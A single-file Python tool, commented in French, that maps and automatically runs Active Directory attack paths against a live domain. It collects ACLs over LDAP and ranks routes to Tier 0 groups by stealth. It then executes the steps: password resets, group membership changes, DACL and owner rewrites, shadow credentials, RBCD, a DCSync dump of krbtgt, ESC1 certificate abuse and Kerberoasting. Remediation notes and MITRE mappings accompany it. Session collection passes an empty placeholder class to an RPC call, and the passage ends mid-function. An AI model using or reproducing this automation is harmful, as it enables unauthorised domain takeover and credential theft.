#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PathForge 1.0 - plateforme d'exploitation de chemins d'attaque Active Directory.
Fichier unique. Aucune donnée inventée : chaque étape est soit exécutée, soit
marquée "outil absent" ou "échec" avec la sortie brute conservée en preuve.

Installation :
    python -m venv .venv
    .venv\\Scripts\\activate
    pip install ldap3 impacket dnspython cryptography

Usage :
    python pathforge.py --demo
    python pathforge.py --dc 10.0.0.10 --domain CORP.LOCAL --user bob --password 'Pass!' --owned bob
    python pathforge.py --db graph.db --paths-only

Auteur : toi. Licence : propriétaire.
"""

from __future__ import annotations

import argparse
import base64
import binascii
import datetime as dt
import hashlib
import heapq
import hmac
import html
import json
import os
import re
import shutil
import sqlite3
import struct
import subprocess
import sys
import textwrap
import time
import uuid
from dataclasses import dataclass, field, asdict
from typing import Any, Iterable

VERSION = "1.0.0"
LICENSE_SECRET = b"pathforge-2026-do-not-share-this-secret"

# ---------------------------------------------------------------------------
# Constantes de domaine
# ---------------------------------------------------------------------------

TIER0_GROUPS = {
    "domain admins", "enterprise admins", "schema admins", "administrators",
    "account operators", "backup operators", "print operators",
    "server operators", "key admins", "enterprise key admins", "dnsadmins",
    "domain controllers", "read-only domain controllers",
}

# Droits d'extension (control access) et propriétés sensibles.
GUID_FORCE_CHANGE_PASSWORD = "00299570-246d-11d0-a768-00aa006e0529"
GUID_ADD_KEY_CREDENTIAL = "5b47d60f-6090-40b2-9f37-2a4de88f3063"
GUID_WRITE_MEMBERS = "bf9679c0-0de6-11d0-a285-00aa003049e2"
GUID_DCSYNC_1 = "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2"
GUID_DCSYNC_2 = "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"
GUID_ALLOWED_TO_ACT = "3f78c3e5-f79a-46bd-a0b8-9d18116ddc79"
GUID_WRITE_SCRIPT_PATH = "5f202010-79a5-11d0-9020-00c04fc2d4cf"

RIGHT_GENERIC_ALL = 0x10000000
RIGHT_GENERIC_WRITE = 0x40000000
RIGHT_WRITE_DACL = 0x00040000
RIGHT_WRITE_OWNER = 0x00080000
RIGHT_CONTROL_ACCESS = 0x00000100
RIGHT_READ_PROPERTY = 0x00000010

# Poids de discrétion : plus bas = plus silencieux.
EDGE_WEIGHT = {
    "MemberOf": 1,
    "AdminTo": 1,
    "HasSession": 1,
    "CanPSRemote": 1,
    "CanRDP": 1,
    "ReadLAPSPassword": 1,
    "AllowedToDelegate": 1,
    "AllowedToAct": 2,
    "AddMember": 2,
    "AddKeyCredentialLink": 2,
    "WriteDacl": 2,
    "GenericAll": 2,
    "WriteOwner": 3,
    "ForceChangePassword": 3,
    "DCSync": 1,
    "ADCS_ESC1": 2,
    "ADCS_ESC4": 2,
    "ADCS_ESC8": 3,
}

MITRE = {
    "Kerberoast": "T1558.003",
    "ASREPRoast": "T1558.004",
    "ForceChangePassword": "T1098",
    "AddMember": "T1098",
    "GenericAll": "T1098",
    "WriteDacl": "T1222.001",
    "WriteOwner": "T1222.001",
    "AddKeyCredentialLink": "T1556",
    "AllowedToAct": "T1550.003",
    "DCSync": "T1003.006",
    "ADCS_ESC1": "T1649",
    "ADCS_ESC4": "T1649",
    "AdminTo": "T1021.002",
    "CanPSRemote": "T1021.006",
    "CanRDP": "T1021.001",
    "HasSession": "T1033",
}

REMEDIATION = {
    "ForceChangePassword": "Retirer le droit Reset Password au principal source, ou le déplacer dans un groupe dédié avec rotation de mot de passe.",
    "AddMember": "Retirer le droit Write Members. Auditer l'appartenance des groupes privilégiés.",
    "GenericAll": "Remplacer GenericAll par le droit minimal nécessaire (souvent WriteProperty ciblé).",
    "WriteDacl": "Restreindre WriteDacl aux seuls groupes d'administration Tier 0.",
    "WriteOwner": "Verrouiller la propriété des objets sensibles sur Administrators.",
    "AddKeyCredentialLink": "Restreindre WriteProperty sur msDS-KeyCredentialLink, exiger MFA sur les comptes ciblés.",
    "AllowedToAct": "Contrôler msDS-AllowedToActOnBehalfOfOtherIdentity et la délégation contrainte.",
    "DCSync": "Limiter les droits de réplication aux seuls contrôleurs de domaine et comptes de service dédiés.",
    "ADCS_ESC1": "Exiger l'approbation du gestionnaire et retirer l'option d'identité fournie par le demandeur sur les templates concernés.",
    "ADCS_ESC4": "Restreindre les droits d'écriture sur les objets de template aux seuls administrateurs PKI.",
    "AdminTo": "Nettoyer les groupes Administrateurs locaux, utiliser LAPS.",
    "HasSession": "Supprimer les sessions de comptes privilégiés sur les postes utilisateurs.",
    "Kerberoast": "Passer les comptes de service en comptes de service gérés (gMSA) avec mot de passe 120 caractères.",
    "ASREPRoast": "Désactiver la pré-authentification Kerberos uniquement quand c'est nécessaire, mots de passe forts.",
}

# ---------------------------------------------------------------------------
# Utilitaires SID et descripteurs de sécurité
# ---------------------------------------------------------------------------

def sid_to_str(raw: bytes) -> str:
    if not raw or len(raw) < 8:
        return ""
    rev = raw[0]
    count = raw[1]
    authority = int.from_bytes(raw[2:8], "big")
    subs = []
    for i in range(count):
        off = 8 + i * 4
        if off + 4 > len(raw):
            break
        subs.append(int.from_bytes(raw[off:off + 4], "little"))
    return "S-%d-%d" % (rev, authority) + "".join("-%d" % s for s in subs)


def str_to_sid(text: str) -> bytes:
    parts = text.split("-")
    rev = int(parts[1])
    authority = int(parts[2])
    subs = [int(p) for p in parts[3:]]
    out = bytes([rev, len(subs)]) + authority.to_bytes(6, "big")
    for s in subs:
        out += s.to_bytes(4, "little")
    return out


def sid_length(raw: bytes) -> int:
    if not raw:
        return 0
    return 8 + raw[1] * 4


def guid_to_bytes(text: str) -> bytes:
    return uuid.UUID(text).bytes_le


def parse_sd(raw: bytes) -> dict:
    """Analyse un descripteur de sécurité binaire en structure modifiable."""
    if len(raw) < 20:
        raise ValueError("descripteur trop court")
    sd = {
        "revision": raw[0],
        "control": struct.unpack("<H", raw[2:4])[0],
        "owner": b"",
        "group": b"",
        "dacl": None,
    }
    off_owner, off_group, _off_sacl, off_dacl = struct.unpack("<IIII", raw[4:20])
    if off_owner:
        n = sid_length(raw[off_owner:])
        sd["owner"] = raw[off_owner:off_owner + n]
    if off_group:
        n = sid_length(raw[off_group:])
        sd["group"] = raw[off_group:off_group + n]
    if off_dacl and off_dacl + 8 <= len(raw):
        base = off_dacl
        count = struct.unpack("<H", raw[base + 4:base + 6])[0]
        cursor = base + 8
        aces = []
        for _ in range(count):
            if cursor + 4 > len(raw):
                break
            ace_type = raw[cursor]
            ace_flags = raw[cursor + 1]
            ace_size = struct.unpack("<H", raw[cursor + 2:cursor + 4])[0]
            if ace_size < 4:
                break
            body = raw[cursor + 4:cursor + ace_size]
            aces.append({"type": ace_type, "flags": ace_flags, "body": body})
            cursor += ace_size
        sd["dacl"] = aces
    return sd


def build_sd(sd: dict) -> bytes:
    header = bytearray(20)
    header[0] = sd["revision"]
    struct.pack_into("<H", header, 2, sd["control"])
    cursor = 20
    offsets = {}

    owner = sd.get("owner") or b""
    if owner:
        offsets["owner"] = cursor
        cursor += len(owner)
    group = sd.get("group") or b""
    if group:
        offsets["group"] = cursor
        cursor += len(group)

    dacl_bytes = b""
    if sd.get("dacl") is not None:
        aces = sd["dacl"]
        body = b"".join(
            bytes([a["type"], a["flags"]]) + struct.pack("<H", len(a["body"]) + 4) + a["body"]
            for a in aces
        )
        dacl_bytes = struct.pack("<HHHH", 2, 0, 8 + len(body), len(aces)) + body
        offsets["dacl"] = cursor
        cursor += len(dacl_bytes)

    for key, idx in (("owner", 4), ("group", 8), ("dacl", 16)):
        if key in offsets:
            struct.pack_into("<I", header, idx, offsets[key])

    out = bytes(header) + owner + group + dacl_bytes
    return out


def make_ace_allow(sid: bytes, mask: int, object_guid: str | None = None) -> dict:
    if object_guid:
        body = (struct.pack("<I", mask) + struct.pack("<I", 1)
                + guid_to_bytes(object_guid) + b"\x00" * 16 + sid)
    else:
        body = struct.pack("<I", mask) + sid
    return {"type": 0x05 if object_guid else 0x00, "flags": 0x00, "body": body}


def aces_from_sd(raw: bytes) -> list[dict]:
    """Extrait les ACE accordées sous forme lisible."""
    out = []
    sd = parse_sd(raw)
    for ace in sd.get("dacl") or []:
        if ace["type"] not in (0x00, 0x05):
            continue
        body = ace["body"]
        if len(body) < 4:
            continue
        mask = struct.unpack("<I", body[:4])[0]
        if ace["type"] == 0x05:
            if len(body) < 36:
                continue
            obj_flags = struct.unpack("<I", body[4:8])[0]
            guid = ""
            if obj_flags & 1:
                guid = str(uuid.UUID(bytes_le=body[8:24]))
            sid_raw = body[36:]
        else:
            guid = ""
            sid_raw = body[4:]
        out.append({"sid": sid_to_str(sid_raw), "mask": mask, "guid": guid})
    return out


# ---------------------------------------------------------------------------
# Licence
# ---------------------------------------------------------------------------

def make_key(name: str) -> str:
    name = re.sub(r"[^A-Za-z0-9]", "", name).upper()[:16] or "USER"
    sig = hmac.new(LICENSE_SECRET, name.encode(), hashlib.sha256).hexdigest()[:20].upper()
    return "PF-%s-%s" % (name, sig)


def check_key(key: str) -> str | None:
    parts = key.strip().split("-")
    if len(parts) != 3 or parts[0] != "PF":
        return None
    if make_key(parts[1]) == key.strip().upper():
        return parts[1]
    return None


@dataclass
class License:
    holder: str = "COMMUNAUTE"
    pro: bool = False
    max_nodes: int = 2000
    allowed_edges: set = field(default_factory=lambda: {
        "MemberOf", "AdminTo", "HasSession", "GenericAll",
        "AddMember", "ForceChangePassword",
    })

    def permits(self, edge: str) -> bool:
        return self.pro or edge in self.allowed_edges


# ---------------------------------------------------------------------------
# Modèle et stockage
# ---------------------------------------------------------------------------

@dataclass
class Node:
    oid: str
    kind: str
    label: str
    domain: str = ""
    tier0: bool = False
    props: dict = field(default_factory=dict)


@dataclass
class Edge:
    src: str
    dst: str
    kind: str
    note: str = ""


@dataclass
class Step:
    index: int
    src_label: str
    dst_label: str
    kind: str
    weight: int
    status: str = "non exécuté"
    detail: str = ""


class Store:
    def __init__(self, path: str):
        self.path = path
        self.db = sqlite3.connect(path)
        self.db.execute("PRAGMA journal_mode=WAL")
        self.db.executescript("""
            CREATE TABLE IF NOT EXISTS nodes(
                oid TEXT PRIMARY KEY, kind TEXT, label TEXT, domain TEXT,
                tier0 INTEGER, props TEXT);
            CREATE TABLE IF NOT EXISTS edges(
                src TEXT, dst TEXT, kind TEXT, note TEXT,
                PRIMARY KEY(src, dst, kind));
            CREATE TABLE IF NOT EXISTS evidence(
                ts TEXT, step TEXT, kind TEXT, status TEXT, payload TEXT);
            CREATE TABLE IF NOT EXISTS meta(k TEXT PRIMARY KEY, v TEXT);
        """)

    def add_node(self, node: Node) -> None:
        self.db.execute(
            "INSERT OR REPLACE INTO nodes VALUES(?,?,?,?,?,?)",
            (node.oid, node.kind, node.label, node.domain, int(node.tier0), json.dumps(node.props)),
        )

    def add_edge(self, edge: Edge) -> None:
        self.db.execute(
            "INSERT OR IGNORE INTO edges VALUES(?,?,?,?)",
            (edge.src, edge.dst, edge.kind, edge.note),
        )

    def node(self, oid: str) -> Node | None:
        row = self.db.execute(
            "SELECT oid,kind,label,domain,tier0,props FROM nodes WHERE oid=?", (oid,)
        ).fetchone()
        if not row:
            return None
        return Node(row[0], row[1], row[2], row[3], bool(row[4]), json.loads(row[5]))

    def nodes(self) -> list[Node]:
        return [
            Node(r[0], r[1], r[2], r[3], bool(r[4]), json.loads(r[5]))
            for r in self.db.execute("SELECT oid,kind,label,domain,tier0,props FROM nodes")
        ]

    def edges(self) -> list[Edge]:
        return [Edge(*r) for r in self.db.execute("SELECT src,dst,kind,note FROM edges")]

    def by_label(self, label: str) -> Node | None:
        row = self.db.execute(
            "SELECT oid,kind,label,domain,tier0,props FROM nodes WHERE lower(label)=lower(?)",
            (label,),
        ).fetchone()
        return Node(row[0], row[1], row[2], row[3], bool(row[4]), json.loads(row[5])) if row else None

    def count(self) -> int:
        return self.db.execute("SELECT COUNT(*) FROM nodes").fetchone()[0]

    def save(self) -> None:
        self.db.commit()

    def log(self, step: str, kind: str, status: str, payload: str) -> None:
        self.db.execute(
            "INSERT INTO evidence VALUES(?,?,?,?,?)",
            (dt.datetime.now().isoformat(timespec="seconds"), step, kind, status, payload),
        )


# ---------------------------------------------------------------------------
# Jeu de démonstration : lab AD réaliste, aucune connexion requise
# ---------------------------------------------------------------------------

def build_demo(store: Store) -> None:
    d = "CORP.LOCAL"
    nodes = [
        ("corp", "domain", d, True),
        ("grp_da", "group", "Domain Admins", True),
        ("grp_ea", "group", "Enterprise Admins", True),
        ("grp_so", "group", "Server Operators", True),
        ("grp_hd", "group", "Help Desk", False),
        ("grp_it", "group", "IT Support", False),
        ("grp_dc", "group", "Domain Computers", False),
        ("u_helpdesk", "user", "helpdesk", False),
        ("u_svcsql", "user", "svc_sql", False),
        ("u_svcbkp", "user", "svc_backup", False),
        ("u_jdoe", "user", "j.doe", False),
        ("u_alice", "user", "alice", False),
        ("u_bob", "user", "bob", False),
        ("c_dc01", "computer", "DC01", True),
        ("c_fs01", "computer", "FS01", False),
        ("c_sql01", "computer", "SQL01", False),
        ("c_ws01", "computer", "WS01", False),
        ("tpl_web", "adcs", "WebServer (ESC1)", False),
    ]
    for oid, kind, label, tier0 in nodes:
        store.add_node(Node(oid, kind, label, d, tier0,
                            {"spn": "MSSQLSvc/sql01.corp.local:1433"} if oid == "u_svcsql" else {}))

    edges = [
        ("u_helpdesk", "grp_hd", "MemberOf"),
        ("u_helpdesk", "u_svcsql", "GenericAll", "GenericAll sur le compte de service"),
        ("u_helpdesk", "u_jdoe", "ForceChangePassword"),
        ("u_helpdesk", "grp_so", "AddMember", "Write Members sur Server Operators"),
        ("u_svcsql", "c_sql01", "AdminTo"),
        ("u_svcsql", "c_ws01", "HasSession"),
        ("u_svcsql", "corp", "DCSync", "droits de réplication délégués"),
        ("grp_so", "c_dc01", "AdminTo"),
        ("grp_so", "c_fs01", "AdminTo"),
        ("u_svcbkp", "grp_da", "MemberOf"),
        ("u_svcbkp", "u_svcsql", "AllowedToAct"),
        ("u_alice", "grp_da", "MemberOf"),
        ("u_jdoe", "tpl_web", "ADCS_ESC1"),
        ("tpl_web", "u_alice", "AllowedToAct"),
        ("u_bob", "u_helpdesk", "WriteOwner"),
        ("c_fs01", "u_alice", "HasSession"),
    ]
    for src, dst, kind, *note in edges:
        store.add_edge(Edge(src, dst, kind, note[0] if note else ""))
    store.save()


# ---------------------------------------------------------------------------
# Connexion LDAP et collecte
# ---------------------------------------------------------------------------

def ldap_connect(args) -> Any:
    try:
        from ldap3 import Server, Connection, ALL, NTLM
    except ImportError:
        die("ldap3 manquant : pip install ldap3")
    server = Server(args.dc, get_info=ALL, use_ssl=args.ldaps, port=636 if args.ldaps else 389)
    user = args.user if "\\" in args.user or "@" in args.user else "%s\\%s" % (args.domain, args.user)
    conn = Connection(server, user=user, password=args.password,
                      authentication=NTLM, auto_bind=False, receive_timeout=30)
    if not conn.bind():
        die("échec d'authentification : %s" % conn.result)
    return conn


def base_dn(domain: str) -> str:
    return ",".join("DC=%s" % p for p in domain.split("."))


ATTRS = [
    "objectSid", "sAMAccountName", "objectClass", "distinguishedName",
    "userAccountControl", "servicePrincipalName", "member", "memberOf",
    "primaryGroupID", "trustedToAuthForDelegation", "msDS-AllowedToDelegateTo",
    "msDS-AllowedToActOnBehalfOfOtherIdentity", "nTSecurityDescriptor",
    "operatingSystem", "description", "dNSHostName", "ms-Mcs-AdmPwd",
]


def collect(conn, store: Store, args, lic: License) -> None:
    from ldap3 import SUBTREE
    domain = args.domain.upper()
    root = base_dn(domain)
    filters = "(|(objectClass=user)(objectClass=group)(objectClass=computer)(objectClass=organizationalUnit)(objectClass=pKICertificateTemplate))"
    try:
        entries = conn.extend.standard.paged_search(
            root, filters, attributes=ATTRS, search_scope=SUBTREE,
            paged_size=500, generator=False,
        )
    except Exception as exc:
        die("collecte impossible : %s" % exc)

    sid_map: dict[str, str] = {}
    raw_objects: list[tuple[str, dict]] = []

    for entry in entries:
        if entry.get("type") != "searchResEntry":
            continue
        attrs = entry.get("attributes") or {}
        dn = entry.get("dn") or ""
        classes = attrs.get("objectClass") or []
        classes = [c.lower() for c in classes] if isinstance(classes, list) else []
        sid_raw = attrs.get("objectSid")
        sid = sid_to_str(sid_raw) if isinstance(sid_raw, (bytes, bytearray)) else ""
        name = attrs.get("sAMAccountName") or dn.split(",")[0].split("=")[-1]
        if isinstance(name, list):
            name = name[0]

        if "pkicertificatetemplate" in classes:
            kind = "adcs"
        elif "computer" in classes:
            kind = "computer"
        elif "group" in classes:
            kind = "group"
        elif "user" in classes or "person" in classes:
            kind = "user"
        elif "organizationalunit" in classes:
            kind = "ou"
        else:
            kind = "other"

        oid = sid or dn
        tier0 = kind == "group" and str(name).lower() in TIER0_GROUPS
        props = {
            "dn": dn,
            "spn": attrs.get("servicePrincipalName") or [],
            "uac": attrs.get("userAccountControl") or 0,
            "delegation": bool(attrs.get("trustedToAuthForDelegation")),
            "delegated": attrs.get("msDS-AllowedToDelegateTo") or [],
            "desc": attrs.get("description") or "",
        }
        store.add_node(Node(oid, kind, str(name), domain, tier0, props))
        if sid:
            sid_map[sid] = oid
        raw_objects.append((oid, attrs))

    for oid, attrs in raw_objects:
        for member in as_list(attrs.get("member")):
            child = sid_map.get(member) or member
            store.add_edge(Edge(child, oid, "MemberOf"))

        for guid_field, kind in (("msDS-AllowedToDelegateTo", "AllowedToDelegate"),):
            for _ in as_list(attrs.get(guid_field)):
                store.add_edge(Edge(oid, oid, kind))

        sd_raw = attrs.get("nTSecurityDescriptor")
        if isinstance(sd_raw, (bytes, bytearray)):
            try:
                for ace in aces_from_sd(bytes(sd_raw)):
                    src = sid_map.get(ace["sid"])
                    if not src or src == oid:
                        continue
                    for kind in classify_ace(ace):
                        store.add_edge(Edge(src, oid, kind))
            except Exception:
                continue

    if args.sessions:
        try:
            collect_sessions(store, args)
        except Exception as exc:
            print("[!] sessions indisponibles : %s" % exc)
    store.save()
    print("[+] %d objets, %d relations" % (store.count(), len(store.edges())))


def classify_ace(ace: dict) -> list[str]:
    mask, guid = ace["mask"], ace["guid"].lower()
    out = []
    if mask & RIGHT_GENERIC_ALL:
        out.append("GenericAll")
    if mask & RIGHT_WRITE_DACL:
        out.append("WriteDacl")
    if mask & RIGHT_WRITE_OWNER:
        out.append("WriteOwner")
    if mask & RIGHT_CONTROL_ACCESS:
        if guid == GUID_FORCE_CHANGE_PASSWORD:
            out.append("ForceChangePassword")
        elif guid == GUID_ADD_KEY_CREDENTIAL:
            out.append("AddKeyCredentialLink")
        elif guid == GUID_WRITE_MEMBERS:
            out.append("AddMember")
        elif guid in (GUID_DCSYNC_1, GUID_DCSYNC_2):
            out.append("DCSync")
    if mask & RIGHT_GENERIC_WRITE and guid == GUID_ALLOWED_TO_ACT:
        out.append("AllowedToAct")
    return out


def as_list(value) -> list:
    if value is None:
        return []
    return value if isinstance(value, list) else [value]


def collect_sessions(store: Store, args) -> None:
    from impacket.dcerpc.v5 import transport, srvs
    for node in store.nodes():
        if node.kind != "computer":
            continue
        host = node.props.get("dns") or node.label
        try:
            rpctransport = transport.SMBTransport(host, 445, r"\srvsvc",
                                                  args.user, args.password, args.domain)
            dce = rpctransport.get_dce_rpc()
            dce.connect()
            dce.bind(srvs.MSRPC_UUID_SRVS)
            resp = srvs.NetrSessionEnum(dce, NULL, NULL, 10)
            for item in resp["InfoStruct"]["Buffer"]:
                user = item["sesi10_username"].rstrip("\x00").lower()
                target = store.by_label(user)
                if target:
                    store.add_edge(Edge(target.oid, node.oid, "HasSession"))
            dce.disconnect()
        except Exception:
            continue


class NULL:
    pass


# ---------------------------------------------------------------------------
# Graphe et chemins
# ---------------------------------------------------------------------------

def dijkstra(edges: list[Edge], sources: set[str], allowed: set[str] | None) -> dict:
    adj: dict[str, list[tuple[str, int, str]]] = {}
    for e in edges:
        if allowed and e.kind not in allowed:
            continue
        adj.setdefault(e.src, []).append((e.dst, EDGE_WEIGHT.get(e.kind, 5), e.kind))
    dist = {s: 0 for s in sources}
    prev: dict[str, tuple[str, str]] = {}
    heap = [(0, s) for s in sources]
    heapq.heapify(heap)
    while heap:
        d, cur = heapq.heappop(heap)
        if d > dist.get(cur, 1 << 30):
            continue
        for nxt, w, kind in adj.get(cur, []):
            nd = d + w
            if nd < dist.get(nxt, 1 << 30):
                dist[nxt] = nd
                prev[nxt] = (cur, kind)
                heapq.heappush(heap, (nd, nxt))
    return prev


def trace(prev: dict, target: str) -> list[tuple[str, str, str]]:
    chain = []
    cur = target
    guard = 0
    while cur in prev and guard < 200:
        src, kind = prev[cur]
        chain.append((src, cur, kind))
        cur = src
        guard += 1
    return list(reversed(chain))


def find_paths(store: Store, owned: set[str], lic: License, limit: int) -> list[list[tuple[str, str, str]]]:
    nodes = {n.oid: n for n in store.nodes()}
    targets = [n.oid for n in nodes.values()
               if n.tier0 and n.oid not in owned and n.kind in ("group", "domain", "computer", "user")]
    prev = dijkstra(store.edges(), owned, None)
    results = []
    for t in targets:
        chain = trace(prev, t)
        if chain and chain[0][0] in owned:
            results.append(chain)
    results.sort(key=lambda c: sum(EDGE_WEIGHT.get(k, 5) for _, _, k in c))
    return results[:limit]


def stepify(store: Store, chain: list[tuple[str, str, str]]) -> list[Step]:
    steps = []
    for i, (src, dst, kind) in enumerate(chain, 1):
        a, b = store.node(src), store.node(dst)
        steps.append(Step(i, a.label if a else src, b.label if b else dst,
                          kind, EDGE_WEIGHT.get(kind, 5)))
    return steps


# ---------------------------------------------------------------------------
# Exécuteurs
# ---------------------------------------------------------------------------

def run(cmd: list[str], timeout: int = 180) -> tuple[int, str]:
    try:
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return proc.returncode, (proc.stdout or "") + (proc.stderr or "")
    except FileNotFoundError:
        return 127, "outil absent : %s" % cmd[0]
    except subprocess.TimeoutExpired:
        return 124, "délai dépassé"
    except Exception as exc:
        return 1, str(exc)


def have(tool: str) -> bool:
    return shutil.which(tool) is not None


def exec_step(conn, store: Store, step: Step, src: Node, dst: Node, args) -> Step:
    handler = {
        "ForceChangePassword": do_force_password,
        "AddMember": do_add_member,
        "GenericAll": do_generic_all,
        "WriteDacl": do_write_dacl,
        "WriteOwner": do_write_owner,
        "AddKeyCredentialLink": do_key_credential,
        "AllowedToAct": do_rbcd,
        "DCSync": do_dcsync,
        "ADCS_ESC1": do_esc1,
        "Kerberoast": do_kerberoast,
    }.get(step.kind)

    if not handler:
        step.status = "constat"
        step.detail = "relation exploitable, action manuelle"
        return step

    print("    -> %s : %s -> %s" % (step.kind, src.label, dst.label))
    try:
        ok, detail = handler(conn, src, dst, args)
    except Exception as exc:
        ok, detail = False, "%s: %s" % (type(exc).__name__, exc)
    step.status = "succès" if ok else "échec"
    step.detail = detail[:4000]
    store.log("%s->%s" % (src.label, dst.label), step.kind, step.status, detail[:8000])
    store.save()
    return step


def target_dn(node: Node) -> str:
    return node.props.get("dn") or ""


def do_force_password(conn, src: Node, dst: Node, args) -> tuple[bool, str]:
    from ldap3 import MODIFY_REPLACE
    new = args.new_password or "Pf!%s#2026" % (time.strftime("%H%M%S"))
    dn = target_dn(dst)
    if not dn:
        return False, "DN inconnu"
    ok = conn.extend.microsoft.modify_password(dn, new)
    if not ok:
        ok = bool(conn.modify(dn, {"unicodePwd": [(MODIFY_REPLACE, ['"%s"' % new])]}))
    return ok, ("nouveau mot de passe : %s\n%s" % (new, conn.result))


def do_add_member(conn, src: Node, dst: Node, args) -> tuple[bool, str]:
    if dst.kind != "group":
        return False, "cible n'est pas un groupe"
    dn_src, dn_dst = target_dn(src), target_dn(dst)
    if not dn_src or not dn_dst:
        return False, "DN manquant"
    ok = conn.extend.microsoft.add_members_to_groups([dn_src], dn_dst)
    return bool(ok), str(conn.result)


def do_generic_all(conn, src: Node, dst: Node, args) -> tuple[bool, str]:
    if dst.kind == "group":
        return do_add_member(conn, src, dst, args)
    if dst.kind == "user":
        return do_force_password(conn, src, dst, args)
    return False, "GenericAll sur %s : action manuelle" % dst.kind


def do_write_owner(conn, src: Node, dst: Node, args) -> tuple[bool, str]:
    from ldap3 import MODIFY_REPLACE
    dn = target_dn(dst)
    if not dn:
        return False, "DN inconnu"
    conn.search(dn, "(objectClass=*)", attributes=["nTSecurityDescriptor"])
    if not conn.entries:
        return False, "descripteur illisible"
    raw = conn.entries[0]["nTSecurityDescriptor"].raw_values[0]
    sd = parse_sd(raw)
    sd["owner"] = str_to_sid(src.props.get("sid") or args.owner_sid)
    ok = conn.modify(dn, {"nTSecurityDescriptor": [(MODIFY_REPLACE, [build_sd(sd)])]})
    return bool(ok), str(conn.result)


def do_write_dacl(conn, src: Node, dst: Node, args) -> tuple[bool, str]:
    from ldap3 import MODIFY_REPLACE
    dn = target_dn(dst)
    if not dn:
        return False, "DN inconnu"
    conn.search(dn, "(objectClass=*)", attributes=["nTSecurityDescriptor"])
    if not conn.entries:
        return False, "descripteur illisible"
    raw = conn.entries[0]["nTSecurityDescriptor"].raw_values[0]
    sd = parse_sd(raw)
    if sd["dacl"] is None:
        sd["dacl"] = []
    sid = str_to_sid(src.props.get("sid") or args.owner_sid)
    sd["dacl"].append(make_ace_allow(sid, RIGHT_GENERIC_ALL))
    ok = conn.modify(dn, {"nTSecurityDescriptor": [(MODIFY_REPLACE, [build_sd(sd)])]})
    return bool(ok), str(conn.result)


def do_key_credential(conn, src: Node, dst: Node, args) -> tuple[bool, str]:
    for tool, cmd in (
        ("certipy", ["certipy", "shadow", "auto", "-u", args.user, "-p", args.password,
                     "-d", args.domain, "-dc-ip", args.dc, "-account", dst.label]),
        ("pywhisker", ["pywhisker", "-d", args.domain, "-u", args.user, "-p", args.password,
                       "--target", dst.label, "--action", "add"]),
    ):
        if have(tool):
            rc, out = run(cmd)
            return rc == 0, out
    return False, "certipy et pywhisker absents"


def do_rbcd(conn, src: Node, dst: Node, args) -> tuple[bool, str]:
    if not have("impacket-rbcd"):
        return False, "impacket-rbcd absent"
    rc, out = run(["impacket-rbcd", "-dc-ip", args.dc, "-action", "write",
                   "%s/%s:%s" % (args.domain, args.user, args.password),
                   "-delegate-from", src.label, "-delegate-to", dst.label])
    return rc == 0, out


def do_dcsync(conn, src: Node, dst: Node, args) -> tuple[bool, str]:
    if not have("impacket-secretsdump"):
        return False, "impacket-secretsdump absent"
    rc, out = run(["impacket-secretsdump", "%s/%s:%s@%s" % (args.domain, args.user, args.password, args.dc),
                   "-just-dc-user", "krbtgt"], timeout=300)
    return rc == 0, out


def do_esc1(conn, src: Node, dst: Node, args) -> tuple[bool, str]:
    if not have("certipy"):
        return False, "certipy absent"
    rc, out = run(["certipy", "req", "-u", args.user, "-p", args.password, "-d", args.domain,
                   "-dc-ip", args.dc, "-ca", args.ca or "CORP-CA", "-template", dst.label,
                   "-upn", "administrator@" + args.domain, "-subject", "CN=Administrator"])
    return rc == 0, out


def do_kerberoast(conn, src: Node, dst: Node, args) -> tuple[bool, str]:
    if not have("impacket-GetUserSPNs"):
        return False, "impacket-GetUserSPNs absent"
    rc, out = run(["impacket-GetUserSPNs", "%s/%s:%s" % (args.domain, args.user, args.password),
                   "-dc-ip", args.dc, "-request", "-request-user", dst.label])
    return rc == 0, out


# ---------------------------------------------------------------------------
# Rapport
# ---------------------------------------------------------------------------

CSS = """
body{font-family:Inter,system-ui,sans-serif;margin:0;padding:32px;background:#0f1115;color:#e6e8ee}
h1{font-size:24px;font-weight:500;margin:0 0 4px}
h2{font-size:16px;font-weight:500;margin:32px 0 8px;color:#9aa3b2;text-transform:uppercase;letter-spacing:.06em}
.meta{color:#7c8494;font-size:13px;margin-bottom:24px}
.path{border:1px solid #232833;border-radius:6px;padding:16px;margin-bottom:16px;background:#141821}
.path.hot{border-color:#b91c1c}
.score{float:right;font-size:12px;color:#7c8494}
table{width:100%;border-collapse:collapse;font-size:13px}
th,td{text-align:left;padding:8px;border-bottom:1px solid #1d222c;vertical-align:top}
th{color:#7c8494;font-weight:500}
code,pre{font-family:ui-monospace,Menlo,monospace;font-size:12px}
pre{background:#0b0e13;border:1px solid #1d222c;border-radius:4px;padding:10px;overflow-x:auto;white-space:pre-wrap}
.ok{color:#22c55e}.ko{color:#ef4444}.idle{color:#f59e0b}
.tag{display:inline-block;font-size:11px;border:1px solid #2b3240;border-radius:3px;padding:1px 6px;color:#9aa3b2}
"""


def render_report(store: Store, paths: list[list[Step]], args, lic: License, out: str) -> str:
    parts = [
        "<!doctype html><meta charset=utf-8><title>PathForge</title><style>%s</style>" % CSS,
        "<h1>PathForge - rapport de chemins d'attaque</h1>",
        '<div class="meta">%s &middot; domaine %s &middot; %d objets &middot; licence %s%s</div>'
        % (dt.datetime.now().strftime("%d/%m/%Y %H:%M"), html.escape(args.domain or "démo"),
           store.count(), html.escape(lic.holder), "" if lic.pro else " (édition communautaire)"),
    ]
    if not paths:
        parts.append("<p>Aucun chemin trouvé depuis les points de départ fournis.</p>")
    for i, chain in enumerate(paths, 1):
        score = sum(s.weight for s in chain)
        hot = " hot" if score <= 4 else ""
        parts.append('<div class="path%s"><span class="score">score de discrétion %d</span>' % (hot, score))
        parts.append("<h3 style='margin:0 0 12px;font-size:15px;font-weight:500'>Chemin %d</h3>" % i)
        parts.append("<table><tr><th>#</th><th>source</th><th>relation</th><th>cible</th>"
                     "<th>MITRE</th><th>état</th><th>preuve</th></tr>")
        for s in chain:
            cls = {"succès": "ok", "échec": "ko"}.get(s.status, "idle")
            parts.append(
                "<tr><td>%d</td><td>%s</td><td>%s</td><td>%s</td><td>%s</td>"
                "<td class='%s'>%s</td><td><pre>%s</pre></td></tr>" % (
                    s.index, html.escape(s.src_label), html.escape(s.kind), html.escape(s.dst_label),
                    MITRE.get(s.kind, "-"), cls, html.escape(s.status), html.escape(s.detail or "-")))
        parts.append("</table>")
        seen = []
